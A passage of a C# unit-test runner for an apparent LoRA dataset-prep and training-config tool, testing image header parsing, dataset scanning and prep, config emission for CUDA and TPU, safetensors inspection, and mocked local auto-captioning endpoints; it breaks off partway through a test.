// Copyright (C) 2026 Daniel Elliott / Barrer Software. All rights reserved.
// SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-LoraForge-Commercial

using System.Buffers.Binary;
using System.Net;
using System.Net.Http.Headers;
using System.Net.Sockets;
using System.Reflection;
using System.Text;
using System.Text.Json;
using LoraForge.Core;

namespace LoraForge.Tests;

public static class TestRunner
{
    private static int _passed;
    private static int _failed;

    public static int Main()
    {
        string tempRoot = Path.Combine(Path.GetTempPath(), $"lora_forge_tests_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            Test("ParsePngHeader", () => TestParsePng(tempRoot));
            Test("ParseApngDetectedAsAnimated", () => TestParseApng(tempRoot));
            Test("ParseJpegHeaderWithAppSegment", () => TestParseJpeg(tempRoot));
            Test("ParseJpegExifOrientationSwapsDimensions", () => TestParseJpegExifOrientation(tempRoot));
            Test("ParseWebPStaticVsAnimated", () => TestParseWebP(tempRoot));
            Test("RejectCorruptAndAnimatedFiles", () => TestCorruptAndAnimated(tempRoot));
            Test("RejectTruncatedPngAndJpegFiles", () => TestTruncatedPngAndJpeg(tempRoot));
            Test("DatasetScannerAuditDedupeAndOutliers", () => TestDatasetScanner(tempRoot));
            Test("AspectBucketScalesFor1024pxSdxl", TestAspectBucketScaling);
            Test("DatasetPrepKohyaAndCaptionInjection", () => TestDatasetPrep(tempRoot));
            Test("DatasetPrepHardlinksAndFlatJsonl", () => TestDatasetPrepHardlinksAndFlat(tempRoot));
            Test("ConfigEmitterCudaPonyAndCloudTpu", () => TestConfigEmitter(tempRoot));
            Test("ConfigEmitterAllArchsCudaAndTpu", TestConfigEmitterAllArchs);
            Test("SafeTensorsHeaderInspector", () => TestSafeTensorsInspector(tempRoot));
            Test("SafeTensorsHavenArchTriggersAndSidecar", () => TestSafeTensorsHavenFeatures(tempRoot));
            Test("SafeTensorsPeftPrefixCompatibilityWarning", () => TestSafeTensorsPeftWarning(tempRoot));
            Test("AutoCaptionerOllamaAndOpenAiMocked", () => TestAutoCaptionerAsync(tempRoot).GetAwaiter().GetResult());
            Test("TpuMultiChipEffectiveBatchAndHavenExportKeys", TestTpuMultiChipAndExportKeys);
            Test("CaptionCuratorAnalyticsAndBulkHygiene", () => TestCaptionCurator(tempRoot));
            Test("ProjectProfileSaveAndLoadRoundTrip", () => TestProjectProfileStore(tempRoot));
            Test("HavenBridgeTelemetryAndSmokeRenderMocked", () => TestHavenBridgeAsync().GetAwaiter().GetResult());
            Test("SafeTensorsPeftToHavenBinaryConverter", () => TestSafeTensorsConverter(tempRoot));
            Test("PerceptualDHashNearDuplicateKeepsHigherRes", () => TestPerceptualNearDuplicates(tempRoot));
            Test("AutoCaptionerModelDiscoveryAndFailFast404", () => TestAutoCaptionerDiscoveryAndFailFastAsync(tempRoot).GetAwaiter().GetResult());
            Test("AutoCaptionerRefusalGuardStylesAndJsonlSync", () => TestAutoCaptionerRefusalStylesAndSyncAsync(tempRoot).GetAwaiter().GetResult());
            Test("PersistentIndexCacheHitsAndIncrementalUpdates", () => TestPersistentIndexCache(tempRoot));
            Test("AutoCaptionerSkipsExactAndNearDuplicates", () => TestAutoCaptionerSkipsDuplicatesAsync(tempRoot).GetAwaiter().GetResult());
            Test("Wd14TaggerModelResolutionFormattingAndProtocol", () => TestWd14TaggerHelpers(tempRoot));
            Test("VideoDatasetScanPrepAndKeyframeConsensus", () => TestVideoDatasetEngineAsync(tempRoot).GetAwaiter().GetResult());
            Test("VideoConfigEmittersAndSafeTensorsWanLtx", () => TestVideoEmittersAndSafeTensors(tempRoot));
            Test("LocalCpuBaselineEmittersAndProfileRoundTrip", () => TestLocalCpuBaselineEmitters(tempRoot));
            Test("LicenseMetadataAndSecurityHardening", () => TestLicenseAndSecurityHardening(tempRoot));
            Test("ApiServerRestAuthAndSseStreaming", () => TestApiServerRestAuthAndSseAsync(tempRoot).GetAwaiter().GetResult());
            Test("CheckpointSamplingAndV02Metadata", TestCheckpointSamplingAndV02Metadata);
            Test("EmbeddedWebUiAndHeadlessEndpointsV03", () => TestEmbeddedWebUiAndHeadlessEndpointsAsync(tempRoot).GetAwaiter().GetResult());
            Test("ServerConfigAndCustomBindAddressV04", () => TestServerConfigAndCustomBindAddressAsync(tempRoot).GetAwaiter().GetResult());
            Test("NetworkStorageBrowserAndNasResilienceV042", () => TestNetworkStorageBrowserAndNasResilienceAsync(tempRoot).GetAwaiter().GetResult());
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }

        Console.WriteLine($"\nLoRA Forge Tests Complete: {_passed} passed, {_failed} failed.");
        return _failed == 0 ? 0 : 1;
    }

    private static void Test(string name, Action body)
    {
        try
        {
            body();
            _passed++;
            Console.WriteLine($"  [PASS] {name}");
        }
        catch (Exception ex)
        {
            _failed++;
            Console.Error.WriteLine($"  [FAIL] {name}: {ex}");
        }
    }

    private static void Assert(bool condition, string message)
    {
        if (!condition) throw new Exception($"Assertion failed: {message}");
    }

    private static byte[] MakeFakePng(int w, int h, byte payloadSalt = 0, bool includeActl = false, bool includeIend = true)
    {
        using var ms = new MemoryStream();
        ms.Write([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]);

        // IHDR chunk (13 bytes payload + 4 len + 4 type + 4 crc = 25 bytes)
        byte[] ihdr = new byte[25];
        BinaryPrimitives.WriteUInt32BigEndian(ihdr.AsSpan(0, 4), 13);
        "IHDR"u8.CopyTo(ihdr.AsSpan(4, 4));
        BinaryPrimitives.WriteUInt32BigEndian(ihdr.AsSpan(8, 4), (uint)w);
        BinaryPrimitives.WriteUInt32BigEndian(ihdr.AsSpan(12, 4), (uint)h);
        ihdr[16] = 8;
        ihdr[24] = payloadSalt;
        ms.Write(ihdr);

        if (includeActl)
        {
            byte[] actl = new byte[20];
            BinaryPrimitives.WriteUInt32BigEndian(actl.AsSpan(0, 4), 8);
            "acTL"u8.CopyTo(actl.AsSpan(4, 4));
            BinaryPrimitives.WriteUInt32BigEndian(actl.AsSpan(8, 4), 2); // 2 frames
            ms.Write(actl);
        }

        byte[] idat = new byte[16];
        BinaryPrimitives.WriteUInt32BigEndian(idat.AsSpan(0, 4), 4);
        "IDAT"u8.CopyTo(idat.AsSpan(4, 4));
        idat[8] = payloadSalt;
        ms.Write(idat);

        if (includeIend)
        {
            ms.Write([0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4E, 0x44, 0xAE, 0x42, 0x60, 0x82]);
        }

        return ms.ToArray();
    }

    private static void TestParsePng(string root)
    {
        string path = Path.Combine(root, "valid.png");
        File.WriteAllBytes(path, MakeFakePng(1024, 768));
        var probe = ImageHeaderParser.ParseFile(path);
        Assert(probe.Format == MediaFormat.Png, $"Expected PNG, got {probe.Format}");
        Assert(probe.Kind == MediaKind.StaticImage, $"Expected StaticImage, got {probe.Kind}");
        Assert(probe.Width == 1024 && probe.Height == 768, $"Expected 1024x768, got {probe.Width}x{probe.Height}");
    }

    private static void TestParseApng(string root)
    {
        string path = Path.Combine(root, "anim.png");
        File.WriteAllBytes(path, MakeFakePng(512, 512, includeActl: true));
        var probe = ImageHeaderParser.ParseFile(path);
        Assert(probe.Format == MediaFormat.Png, $"Expected PNG format, got {probe.Format}");
        Assert(probe.Kind == MediaKind.AnimatedOrVideo && probe.IsAnimated, "APNG acTL should be detected as animated");
    }

    private static void TestParseJpeg(string root)
    {
        string path = Path.Combine(root, "valid.jpg");
        byte[] jpg =
        [
            0xFF, 0xD8,
            0xFF, 0xE0, 0x00, 0x06, 0x4A, 0x46, 0x49, 0x46,
            0xFF, 0xC0, 0x00, 0x0B, 0x08, 0x01, 0xE0, 0x02, 0x80, 0x03, 0x01, 0x11, 0x00,
            0xFF, 0xD9
        ];
        File.WriteAllBytes(path, jpg);
        var probe = ImageHeaderParser.ParseFile(path);
        Assert(probe.Format == MediaFormat.Jpeg && probe.Kind == MediaKind.StaticImage, "Expected valid JPEG");
        Assert(probe.Width == 640 && probe.Height == 480, $"Expected 640x480, got {probe.Width}x{probe.Height}");
    }

    private static void TestParseJpegExifOrientation(string root)
    {
        string path = Path.Combine(root, "rotated.jpg");
        // APP1 payload: "Exif\0\0" (6) + TIFF LE header (8) + IFD0 count=1 (2) + Orientation tag 0x0112 value=6 (12) = 28 bytes; segLen = 30
        byte[] app1Payload =
        [
            (byte)'E', (byte)'x', (byte)'i', (byte)'f', 0x00, 0x00,
            (byte)'I', (byte)'I', 0x2A, 0x00, 0x08, 0x00, 0x00, 0x00,
            0x01, 0x00,
            0x12, 0x01, 0x03, 0x00, 0x01, 0x00, 0x00, 0x00, 0x06, 0x00, 0x00, 0x00
        ];
        using var ms = new MemoryStream();
        ms.Write([0xFF, 0xD8]);
        ms.Write([0xFF, 0xE1, 0x00, (byte)(app1Payload.Length + 2)]);
        ms.Write(app1Payload);
        // SOF0 coded as 640x480 -> rotated 90 deg CW (orient 6) => visual 480x640
        ms.Write([0xFF, 0xC0, 0x00, 0x0B, 0x08, 0x01, 0xE0, 0x02, 0x80, 0x03, 0x01, 0x11, 0x00, 0xFF, 0xD9]);
        File.WriteAllBytes(path, ms.ToArray());

        var probe = ImageHeaderParser.ParseFile(path);
        Assert(probe.Kind == MediaKind.StaticImage, "Expected valid rotated JPEG");
        Assert(probe.Width == 480 && probe.Height == 640, $"Expected swapped 480x640, got {probe.Width}x{probe.Height}");
    }

    private static void TestParseWebP(string root)
    {
        byte[] MakeVp8x(int w, int h, bool anim)
        {
            byte[] b = new byte[30];
            "RIFF"u8.CopyTo(b.AsSpan(0, 4));
            BinaryPrimitives.WriteUInt32LittleEndian(b.AsSpan(4, 4), 22);
            "WEBP"u8.CopyTo(b.AsSpan(8, 4));
            "VP8X"u8.CopyTo(b.AsSpan(12, 4));
            b[20] = anim ? (byte)0x02 : (byte)0x00;
            int wm = w - 1, hm = h - 1;
            b[24] = (byte)(wm & 0xFF); b[25] = (byte)((wm >> 8) & 0xFF); b[26] = (byte)((wm >> 16) & 0xFF);
            b[27] = (byte)(hm & 0xFF); b[28] = (byte)((hm >> 8) & 0xFF); b[29] = (byte)((hm >> 16) & 0xFF);
            return b;
        }

        string staticPath = Path.Combine(root, "static.webp");
        string animPath = Path.Combine(root, "anim.webp");
        File.WriteAllBytes(staticPath, MakeVp8x(512, 768, false));
        File.WriteAllBytes(animPath, MakeVp8x(512, 512, true));

        var p1 = ImageHeaderParser.ParseFile(staticPath);
        var p2 = ImageHeaderParser.ParseFile(animPath);
        Assert(p1.Kind == MediaKind.StaticImage && p1.Width == 512 && p1.Height == 768, "Static WebP failed");
        Assert(p2.Kind == MediaKind.AnimatedOrVideo && p2.IsAnimated, "Animated WebP failed");
    }

    private static void TestCorruptAndAnimated(string root)
    {
        string empty = Path.Combine(root, "empty.jpg");
        string gif = Path.Combine(root, "loop.gif");
        string mp4 = Path.Combine(root, "clip.mp4");
        File.WriteAllBytes(empty, [0x00, 0x01]);
        File.WriteAllBytes(gif, "GIF89a\x80\x00\x80\x00\x00\x00"u8.ToArray());
        File.WriteAllBytes(mp4, [0x00, 0x00, 0x00, 0x18, (byte)'f', (byte)'t', (byte)'y', (byte)'p', (byte)'i', (byte)'s', (byte)'o', (byte)'m']);

        Assert(ImageHeaderParser.ParseFile(empty).Kind == MediaKind.Corrupt, "Empty should be corrupt");
        Assert(ImageHeaderParser.ParseFile(gif).Kind == MediaKind.AnimatedOrVideo, "GIF should be animated");
        Assert(ImageHeaderParser.ParseFile(mp4).Kind == MediaKind.AnimatedOrVideo, "MP4 should be video");
    }

    private static void TestTruncatedPngAndJpeg(string root)
    {
        string truncPng = Path.Combine(root, "truncated.png");
        File.WriteAllBytes(truncPng, MakeFakePng(1024, 1024, payloadSalt: 7, includeIend: false));
        var pRes = ImageHeaderParser.ParseFile(truncPng);
        Assert(pRes.Format == MediaFormat.Png && pRes.Kind == MediaKind.Corrupt,
            $"Expected truncated PNG without IEND to be Corrupt, got {pRes.Kind}");

        string truncJpg = Path.Combine(root, "truncated.jpg");
        byte[] jpgNoEoi =
        [
            0xFF, 0xD8,
            0xFF, 0xE0, 0x00, 0x06, 0x4A, 0x46, 0x49, 0x46,
            0xFF, 0xC0, 0x00, 0x0B, 0x08, 0x01, 0xE0, 0x02, 0x80, 0x03, 0x01, 0x11, 0x00,
            0xFF, 0xDA, 0x00, 0x08, 0x01, 0x01, 0x00, 0x00, 0x3F, 0x00, 0x55, 0xAA
        ];
        File.WriteAllBytes(truncJpg, jpgNoEoi);
        var jRes = ImageHeaderParser.ParseFile(truncJpg);
        Assert(jRes.Format == MediaFormat.Jpeg && jRes.Kind == MediaKind.Corrupt,
            $"Expected truncated JPEG without EOI (0xFFD9) to be Corrupt, got {jRes.Kind}");
    }

    private static void TestDatasetScanner(string root)
    {
        string ds = Path.Combine(root, "scan_ds");
        Directory.CreateDirectory(ds);

        File.WriteAllBytes(Path.Combine(ds, "a_clean1.png"), MakeFakePng(512, 768, 1));
        File.WriteAllText(Path.Combine(ds, "a_clean1.txt"), "studio lighting, armor");
        File.WriteAllBytes(Path.Combine(ds, "b_clean1_dup.png"), MakeFakePng(512, 768, 1));
        File.WriteAllBytes(Path.Combine(ds, "c_lowres.png"), MakeFakePng(256, 256, 2));
        File.WriteAllBytes(Path.Combine(ds, "d_comic_strip.png"), MakeFakePng(500, 2000, 3));
        File.WriteAllBytes(Path.Combine(ds, "e_video.mp4"), [0x00, 0x00, 0x00, 0x18, (byte)'f', (byte)'t', (byte)'y', (byte)'p', (byte)'i', (byte)'s', (byte)'o', (byte)'m']);
        File.WriteAllBytes(Path.Combine(ds, "f_bad.png"), [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00]);

        var report = DatasetScanner.Scan(ds, new DatasetScanOptions { TargetResolution = 512, MinShortSide = 384, MaxAspectRatio = 2.2 });
        Assert(report.TotalFiles == 7, $"Expected 7 total files, got {report.TotalFiles}");
        Assert(report.CuratedCleanCount == 1, $"Expected 1 clean image, got {report.CuratedCleanCount}");
        Assert(report.DuplicateCount == 1, $"Expected 1 duplicate, got {report.DuplicateCount}");
        Assert(report.LowResCount == 1, $"Expected 1 low-res, got {report.LowResCount}");
        Assert(report.ExtremeAspectCount == 1, $"Expected 1 extreme aspect, got {report.ExtremeAspectCount}");
        Assert(report.AnimatedOrVideoCount == 1, $"Expected 1 video, got {report.AnimatedOrVideoCount}");
        Assert(report.CorruptCount == 1, $"Expected 1 corrupt, got {report.CorruptCount}");
        Assert(report.ImagesWithCaptions == 1, $"Expected 1 captioned image, got {report.ImagesWithCaptions}");
    }

    private static void TestAspectBucketScaling()
    {
        var opts1024 = new DatasetScanOptions { TargetResolution = 1024 };
        var (bw, bh) = DatasetScanner.ComputeAspectBucket(1920, 1080, opts1024);
        Assert(bw == 1344 && bh == 768, $"Expected 1344x768 for 16:9 @ 1024px, got {bw}x{bh}");
    }

    private static void TestDatasetPrep(string root)
    {
        string src = Path.Combine(root, "prep_src");
        string dst = Path.Combine(root, "prep_dst");
        Directory.CreateDirectory(src);

        File.WriteAllBytes(Path.Combine(src, "01_hascap.png"), MakeFakePng(512, 512, 10));
        File.WriteAllText(Path.Combine(src, "01_hascap.txt"), "dramatic shading, crisp lines");
        File.WriteAllBytes(Path.Combine(src, "02_nocap.png"), MakeFakePng(640, 640, 20));
        File.WriteAllBytes(Path.Combine(src, "03_skip_gif.gif"), "GIF89a\x40\x00\x40\x00\x00\x00"u8.ToArray());

        var report = DatasetScanner.Scan(src);
        var summary = DatasetPrepEngine.Prepare(report, new DatasetPrepOptions
        {
            SourceDirectory = src,
            OutputDirectory = dst,
            TriggerWord = "forge_style",
            Repeats = 4,
            DefaultFallbackTags = "clean artwork"
        });

        Assert(summary.ExportedImages == 2, $"Expected 2 exported images, got {summary.ExportedImages}");
        Assert(summary.CaptionsPreserved == 1, $"Expected 1 preserved caption, got {summary.CaptionsPreserved}");
        Assert(summary.CaptionsWritten == 1, $"Expected 1 synthesized caption, got {summary.CaptionsWritten}");
        Assert(Directory.Exists(Path.Combine(dst, "train", "4_forge_style")), "Kohya repeat folder missing");

        string cap1 = File.ReadAllText(Path.Combine(dst, "train", "4_forge_style", "000001_01_hascap.txt"));
        string cap2 = File.ReadAllText(Path.Combine(dst, "train", "4_forge_style", "000002_02_nocap.txt"));
        Assert(cap1.StartsWith("forge_style, dramatic shading"), $"Trigger injection mismatch: {cap1}");
        Assert(cap2 == "forge_style, clean artwork", $"Fallback synthesis mismatch: {cap2}");
        Assert(File.Exists(summary.ManifestPath), "metadata.jsonl missing");
    }

    private static void TestDatasetPrepHardlinksAndFlat(string root)
    {
        string src = Path.Combine(root, "hl_src");
        string dst = Path.Combine(root, "hl_dst");
        Directory.CreateDirectory(src);

        File.WriteAllBytes(Path.Combine(src, "img1.png"), MakeFakePng(1024, 1024, 31));
        File.WriteAllBytes(Path.Combine(src, "img2.png"), MakeFakePng(1024, 1024, 32));

        var report = DatasetScanner.Scan(src, new DatasetScanOptions { TargetResolution = 1024, MinShortSide = 512 });
        var summary = DatasetPrepEngine.Prepare(report, new DatasetPrepOptions
        {
            SourceDirectory = src,
            OutputDirectory = dst,
            TriggerWord = "my custom style",
            UseKohyaFolderLayout = false,
            HardlinkWhenPossible = true
        });

        Assert(summary.ExportedImages == 2, $"Expected 2 exported images, got {summary.ExportedImages}");
        Assert(summary.HardlinkedImages == 2 && summary.CopiedImages == 0,
            $"Expected 2 hardlinked / 0 copied on same volume, got {summary.HardlinkedImages}/{summary.CopiedImages}");
        Assert(File.Exists(Path.Combine(dst, "metadata.jsonl")), "Root metadata.jsonl missing");
        Assert(File.Exists(Path.Combine(dst, "train", "images", "metadata.jsonl")), "HF imagefolder metadata.jsonl missing");
    }

    private static void TestConfigEmitter(string root)
    {
        var ponyProfile = TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.PonyXl, ComputeTarget.CudaSdScripts, "pony_test", "tr tok") with
        {
            ImageCount = 200,
            Repeats = 5,
            Epochs = 10,
            BatchSize = 4
        };
        var ponyPlan = TrainingConfigEmitter.BuildPlan(ponyProfile);
        Assert(ponyPlan.StepsPerEpoch == 250, $"Expected 250 steps/epoch, got {ponyPlan.StepsPerEpoch}");
        Assert(ponyPlan.TotalSteps == 2500, $"Expected 2500 total steps, got {ponyPlan.TotalSteps}");
        Assert(ponyPlan.EmittedFiles["dataset.toml"].Contains("./train/5_tr_tok"), "Expected sanitized trigger folder in dataset.toml");
        Assert(ponyPlan.EmittedFiles["train_lora.sh"].Contains("sdxl_train_network.py"), "Expected sdxl_train_network.py");
        Assert(ponyPlan.EmittedFiles["train_lora.sh"].Contains("--clip_skip 2"), "Expected --clip_skip 2 for PonyXL");
        Assert(ponyPlan.EmittedFiles.ContainsKey("auto_caption.py"), "Expected auto_caption.py in bundle");
        Assert(ponyPlan.EmittedFiles.ContainsKey("pony_test.json"), "Expected Haven sidecar JSON in bundle");

        var tpuProfile = TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Sd15, ComputeTarget.CloudTpuXla, "tpu_test", "tr_tok");
        var tpuPlan = TrainingConfigEmitter.BuildPlan(tpuProfile);
        Assert(tpuPlan.EmittedFiles.ContainsKey("train_lora_tpu.py"), "Missing train_lora_tpu.py");
        Assert(tpuPlan.EmittedFiles["train_lora_tpu.py"].Contains("torch_xla"), "Expected torch_xla import");
        Assert(tpuPlan.EmittedFiles["provision_tpu.sh"].Contains("gcloud compute tpus tpu-vm create"), "Expected TPU create command");
        Assert(tpuPlan.EmittedFiles["provision_tpu.sh"].Contains("--spot"), "Expected --spot flag by default");

        string bundleDir = Path.Combine(root, "emitted_tpu");
        TrainingConfigEmitter.WritePlanToDirectory(tpuPlan, bundleDir);
        Assert(File.Exists(Path.Combine(bundleDir, "train_lora_tpu.py")), "Written bundle file missing");
    }

    private static void TestConfigEmitterAllArchs()
    {
        // SDXL TPU -> dual encoders + added_cond_kwargs
        var sdxlTpu = TrainingConfigEmitter.BuildPlan(
            TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Sdxl, ComputeTarget.CloudTpuXla, "sdxl_job", "xl_trig") with
            {
                TpuAcceleratorType = "v6e-1"
            });
        Assert(sdxlTpu.EmittedFiles["train_lora_tpu.py"].Contains("CLIPTextModelWithProjection"), "SDXL TPU must load dual CLIP encoders");
        Assert(sdxlTpu.EmittedFiles["train_lora_tpu.py"].Contains("added_cond_kwargs"), "SDXL TPU must pass added_cond_kwargs");
        Assert(sdxlTpu.EmittedFiles["provision_tpu.sh"].Contains("v2-alpha-tpuv6e"), "v6e-1 should select v2-alpha-tpuv6e runtime");

        // Pony XL TPU -> clip_skip=-3
        var ponyTpu = TrainingConfigEmitter.BuildPlan(
            TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.PonyXl, ComputeTarget.CloudTpuXla, "pony_tpu", "pony_trig"));
        Assert(ponyTpu.EmittedFiles["train_lora_tpu.py"].Contains("CLIP_HIDDEN_INDEX = -3"), "Pony XL TPU should use hidden index -3");

        // FLUX CUDA -> networks.lora_flux + split weights + --sdpa
        var fluxCuda = TrainingConfigEmitter.BuildPlan(
            TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Flux1, ComputeTarget.CudaSdScripts, "flux_job", "flux_trig"));
        Assert(fluxCuda.EmittedFiles["train_lora.sh"].Contains("networks.lora_flux"), "FLUX CUDA must use networks.lora_flux");
        Assert(fluxCuda.EmittedFiles["train_lora.sh"].Contains("--t5xxl="), "FLUX CUDA must pass --t5xxl");
        Assert(!fluxCuda.EmittedFiles["train_lora.sh"].Contains("--xformers"), "FLUX CUDA should use --sdpa instead of --xformers");

        // FLUX TPU -> FluxTransformer2DModel + T5EncoderModel
        var fluxTpu = TrainingConfigEmitter.BuildPlan(
            TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Flux1, ComputeTarget.CloudTpuXla, "flux_tpu", "flux_trig"));
        Assert(fluxTpu.EmittedFiles["train_lora_tpu.py"].Contains("FluxTransformer2DModel"), "FLUX TPU must use FluxTransformer2DModel");
        Assert(fluxTpu.EmittedFiles["train_lora_tpu.py"].Contains("T5EncoderModel"), "FLUX TPU must use T5EncoderModel");

        Assert(TrainingConfigEmitter.ResolveTpuRuntimeVersion("v4-8") == "tpu-ubuntu2204-base", "v4 runtime mismatch");
    }

    private static void TestSafeTensorsInspector(string root)
    {
        string path = Path.Combine(root, "mock_lora.safetensors");
        string headerJson = """{"__metadata__":{"ss_output_name":"unit_lora","ss_network_dim":"32","ss_network_alpha":"16","ss_steps":"1200"},"lora_unet.lora_down.weight":{"dtype":"F16","shape":[32,768],"data_offsets":[0,49152]}}""";
        WriteMockSafeTensors(path, headerJson, 49152);

        var inspected = SafeTensorsInspector.Inspect(path);
        Assert(inspected.TensorCount == 1, $"Expected 1 tensor, got {inspected.TensorCount}");
        Assert(inspected.TotalTensorBytes == 49152, $"Expected 49152 bytes, got {inspected.TotalTensorBytes}");
        Assert(inspected.InferredRank == 32, $"Expected rank 32, got {inspected.InferredRank}");
        Assert(inspected.NetworkAlpha == 16, $"Expected alpha 16, got {inspected.NetworkAlpha}");
        Assert(Math.Abs(inspected.RecommendedWeight - 1.0) < 0.001, $"Expected rec weight 1.0 for 16/32 ratio, got {inspected.RecommendedWeight}");
        Assert(inspected.OutputName == "unit_lora", $"Expected unit_lora, got {inspected.OutputName}");
    }

    private static void TestSafeTensorsHavenFeatures(string root)
    {
        string path = Path.Combine(root, "sdxl_adapter.safetensors");
        string headerJson = """
            {
              "__metadata__": {
                "ss_output_name": "cyber_armor_xl",
                "ss_network_dim": "32",
                "ss_network_alpha": "32",
                "ss_dataset_dirs": "{\"5_cyber_armor\":{\"n_repeats\":5,\"img_count\":120}}",
                "ss_tag_frequency": "{\"5_cyber_armor\":{\"cyber_armor\":120,\"neon glow\":95,\"studio lighting\":60}}"
              },
              "lora_te2_text_model_encoder_layers_0.lora_down.weight": {"dtype":"F16","shape":[32,1280],"data_offsets":[0,81920]},
              "lora_unet_down_blocks_1_attentions_0_transformer_blocks_0_attn2_to_k.lora_down.weight": {"dtype":"F16","shape":[32,2048],"data_offsets":[81920,212992]}
            }
            """;
        WriteMockSafeTensors(path, headerJson, 212992);

        var inspected = SafeTensorsInspector.Inspect(path);
        Assert(inspected.DetectedArchitecture == "sdxl", $"Expected sdxl arch from tensor keys, got {inspected.DetectedArchitecture}");
        Assert(inspected.Triggers.Contains("cyber_armor"), "Expected trigger extracted from ss_dataset_dirs");
        Assert(inspected.TopTags.Count == 3 && inspected.TopTags[0].StartsWith("cyber_armor"), "Expected sorted top tags");

        string sidecarPath = SafeTensorsInspector.WriteHavenSidecar(inspected, "extra_trigger");
        Assert(File.Exists(sidecarPath), "Haven sidecar JSON not written");
        using var doc = JsonDocument.Parse(File.ReadAllText(sidecarPath));
        Assert(doc.RootElement.GetProperty("baseModel").GetString() == "SDXL 1.0", "Sidecar baseModel mismatch");
        Assert(doc.RootElement.GetProperty("activation text").GetString()!.Contains("extra_trigger"), "Sidecar trigger missing");

        var reinspected = SafeTensorsInspector.Inspect(path);
        Assert(reinspected.SidecarPath == sidecarPath, "Expected sibling sidecar discovery");
        Assert(reinspected.Triggers.Contains("extra_trigger"), "Expected trigger loaded from sibling sidecar");
    }

    private static async Task TestAutoCaptionerAsync(string root)
    {
        string ds = Path.Combine(root, "cap_ds");
        Directory.CreateDirectory(ds);
        File.WriteAllBytes(Path.Combine(ds, "01_new.png"), MakeFakePng(512, 512, 1));
        File.WriteAllBytes(Path.Combine(ds, "02_existing.png"), MakeFakePng(512, 512, 2));
        File.WriteAllText(Path.Combine(ds, "02_existing.txt"), "already captioned");

        // 1. Test Ollama endpoint + resumable skip
        var ollamaHandler = new MockVisionHandler(req =>
        {
            Assert(req.RequestUri!.AbsolutePath.EndsWith("/api/generate"), $"Unexpected Ollama path: {req.RequestUri}");
            return """{"response":"Tags: dramatic lighting, neon armor, dramatic lighting."}""";
        });

        var res1 = await AutoCaptioner.CaptionDirectoryAsync(new AutoCaptionOptions
        {
            DatasetDirectory = ds,
            EndpointUrl = "http://127.0.0.1:11434",
            ModelName = "llava",
            TriggerWord = "forge_tok",
            OverwriteExisting = false
        }, httpHandler: ollamaHandler);

        Assert(res1.CaptionedCount == 1 && res1.SkippedExistingCount == 1 && res1.FailedCount == 0,
            $"Unexpected Ollama summary: {res1.CaptionedCount}/{res1.SkippedExistingCount}/{res1.FailedCount}");
        string cap1 = File.ReadAllText(Path.Combine(ds, "01_new.txt"));
        Assert(cap1 == "forge_tok, dramatic lighting, neon armor", $"Caption normalization mismatch: '{cap1}'");

        // 2. Test OpenAI-compatible vision endpoint + overwrite
        var openaiHandler = new MockVisionHandler(req =>
        {
            Assert(req.RequestUri!.AbsolutePath.EndsWith("/v1/chat/completions"), $"Unexpected OpenAI path: {req.RequestUri}");
            return """{"choices":[{"message":{"content":"studio portrait, crisp detail"}}]}""";
        });

        var res2 = await AutoCaptioner.CaptionDirectoryAsync(new AutoCaptionOptions
        {
            DatasetDirectory = ds,
            EndpointUrl = "http://127.0.0.1:8080/v1",
            ModelName = "qwen2-vl",
            TriggerWord = "forge_tok",
            OverwriteExisting = true
        }, httpHandler: openaiHandler);

        Assert(res2.CaptionedCount == 2 && res2.FailedCount == 0, $"Expected 2 overwritten captions, got {res2.CaptionedCount}");
        string cap2 = File.ReadAllText(Path.Combine(ds, "02_existing.txt"));
        Assert(cap2 == "forge_tok, studio portrait, crisp detail", $"OpenAI caption mismatch: '{cap2}'");
    }

    private static async Task TestAutoCaptionerDiscoveryAndFailFastAsync(string root)
    {
        // 1. Verify Ollama vision payload disables thinking mode (`think: false`), overrides system prompt, and caps `num_ctx`.
        var (_, ollamaBody) = AutoCaptioner.BuildVisionRequest("http://127.0.0.1:11434", "gemma4:e2b", "tags", [1, 2, 3], MediaFormat.Png, ollamaNumCtx: 2048);
        Assert(ollamaBody.Contains("\"think\":false"), $"Expected think:false in Ollama payload: {ollamaBody}");
        Assert(ollamaBody.Contains("\"num_ctx\":2048"), $"Expected num_ctx:2048 in Ollama payload: {ollamaBody}");
        Assert(ollamaBody.Contains("\"system\":\""), $"Expected per-request system override in Ollama payload: {ollamaBody}");

        var (_, openaiBody) = AutoCaptioner.BuildVisionRequest("http://127.0.0.1:8080/v1", "joycaption", "tags", [1, 2, 3], MediaFormat.Jpeg);
        Assert(openaiBody.Contains("\"role\":\"system\""), $"Expected system message in OpenAI payload: {openaiBody}");
        Assert(AutoCaptioner.GetPresetPrompt(CaptionStyle.BooruTags).Contains("body type", StringComparison.OrdinalIgnoreCase),
            "Expected BooruTags preset to explicitly request body/pose details");

        // 2. Verify Ollama /api/tags model discovery prioritizes vision/multimodal models.
        var tagsHandler = new MockVisionHandler(req =>
        {
            Assert(req.RequestUri!.AbsolutePath == "/api/tags", $"Unexpected path: {req.RequestUri}");
            return """{"models":[{"name":"tinyllama:latest"},{"name":"gemma4-nano:e2b-multimodal"},{"name":"qwen3.5:2b"}]}""";
        });
        var models = await AutoCaptioner.ListModelsAsync("http://127.0.0.1:11434", httpHandler: tagsHandler);
        Assert(models.Count == 3, $"Expected 3 models, got {models.Count}");
        Assert(models[0] == "gemma4-nano:e2b-multimodal" && models[1] == "qwen3.5:2b",
            $"Expected vision models sorted first, got: {string.Join(", ", models)}");

        // 3. Verify HTTP 404 model-not-found fails fast instead of hammering all images.
        string ds = Path.Combine(root, "failfast_ds");
        Directory.CreateDirectory(ds);
        for (int i = 1; i <= 25; i++)
        {
            File.WriteAllBytes(Path.Combine(ds, $"img_{i:D2}.png"), MakeFakePng(512, 512, (byte)i));
        }

        int callCount = 0;
